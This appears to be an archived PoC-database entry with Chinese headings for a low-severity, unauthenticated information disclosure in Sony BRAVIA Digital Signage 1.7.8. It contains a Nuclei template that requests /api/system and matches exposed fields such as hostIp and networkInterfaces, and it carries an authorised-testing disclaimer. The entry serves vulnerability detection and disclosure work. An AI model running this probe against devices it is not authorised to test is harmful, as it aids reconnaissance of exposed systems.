---
title: 'sony-bravia-disclosure: Sony BRAVIA Digital Signage 1.7.8 System API Information Disclosure'
cve: ''
severity: 低危
type: ''
vendor: ''
product: Sony BRAVIA Digital Signage
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/misconfiguration/sony-bravia-disclosure.yaml
biupoc_url: https://poc.biu.life/ti/JC5TOCr1fjOTGW1__HVbVbpKBdwdHbgFb7RG0GYJbdXYXSBTmoti-Tr2TO92IGDxqEKZ-8dLKeSN0SzRX2wyzKPZTu4FrskBHb4nMwkWQYLslqnS0Xx58l88qAcCcDGh8yesnn953DwYmMg
references:
- https://www.vulncheck.com/advisories/sony-bravia-digital-signage-unauthenticated-system-api-information-disclosure
- https://www.zeroscience.mk/old2/en/vulnerabilities/ZSL-2020-5610.php
- https://www.exploit-db.com/exploits/49187
- https://nvd.nist.gov/vuln/detail/CVE-2020-36922
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/misconfiguration/sony-bravia-disclosure.yaml
- https://forum.it.mk/threads/sony-bravia-digital-signage-1-7-8-system-api-information-disclosure.76988/
- https://github.com/advisories/GHSA-xx55-j824-wmvf
- https://www.sentinelone.com/vulnerability-database/cve-2020-36922/
- https://cve.imfht.com/detail/CVE-2020-36922?lang=en
- https://github.com/ping-0day/templates/blob/main/sony-bravia-disclosure.yaml
---

# sony-bravia-disclosure: Sony BRAVIA Digital Signage 1.7.8 System API Information Disclosure

> 数据来源：[BiuPoC](https://poc.biu.life/ti/JC5TOCr1fjOTGW1__HVbVbpKBdwdHbgFb7RG0GYJbdXYXSBTmoti-Tr2TO92IGDxqEKZ-8dLKeSN0SzRX2wyzKPZTu4FrskBHb4nMwkWQYLslqnS0Xx58l88qAcCcDGh8yesnn953DwYmMg) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：低危
- **影响产品**：Sony BRAVIA Digital Signage
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

The application is vulnerable to sensitive information disclosure vulnerability. An unauthenticated attacker can visit several API endpoints and disclose information running on the device.

## PoC

```yaml
id: sony-bravia-disclosure

info:
  name: Sony BRAVIA Digital Signage 1.7.8 System API Information Disclosure
  author: geeknik
  severity: low
  description: |
    The application is vulnerable to sensitive information disclosure vulnerability. An unauthenticated attacker can visit several API endpoints and disclose information running on the device.
  reference:
    - https://www.zeroscience.mk/en/vulnerabilities/ZSL-2020-5610.php
    - https://www.zeroscience.mk/codes/sonybravia_sysinfo.txt
  metadata:
    max-request: 1
  tags: misconfig,sony,unauth,exposure,vuln

http:
  - method: GET
    path:
      - '{{BaseURL}}/api/system'

    matchers-condition: and
    matchers:
      - type: word
        part: body
        words:
          - '"contentsServer":'
          - '"networkInterfaces":'
          - '"serverTime":'
          - '"hostIp":'
        condition: and

      - type: word
        part: header
        words:
          - "text/plain"
          - "application/json"
        condition: or

      - type: status
        status:
          - 200
# digest: 4a0a0047304502205aa7be3a54930faa58fd1b8c838ccc533f349d2207b025c2aca00e3c5cbb21f4022100e5fa51a5a00eb21d2d860f5b74778ba4c77fb0025fb82a06fe29be6f03a9ae87:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_sony-bravia-disclosure-sony-bravia-digital-signage-1-7-8-system-api-information-disclosure.yaml`](../../pocs/2025/2025_sony-bravia-disclosure-sony-bravia-digital-signage-1-7-8-system-api-information-disclosure.yaml)


## 参考链接

- https://www.vulncheck.com/advisories/sony-bravia-digital-signage-unauthenticated-system-api-information-disclosure
- https://www.zeroscience.mk/old2/en/vulnerabilities/ZSL-2020-5610.php
- https://www.exploit-db.com/exploits/49187
- https://nvd.nist.gov/vuln/detail/CVE-2020-36922
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/misconfiguration/sony-bravia-disclosure.yaml
- https://forum.it.mk/threads/sony-bravia-digital-signage-1-7-8-system-api-information-disclosure.76988/
- https://github.com/advisories/GHSA-xx55-j824-wmvf
- https://www.sentinelone.com/vulnerability-database/cve-2020-36922/
- https://cve.imfht.com/detail/CVE-2020-36922?lang=en
- https://github.com/ping-0day/templates/blob/main/sony-bravia-disclosure.yaml
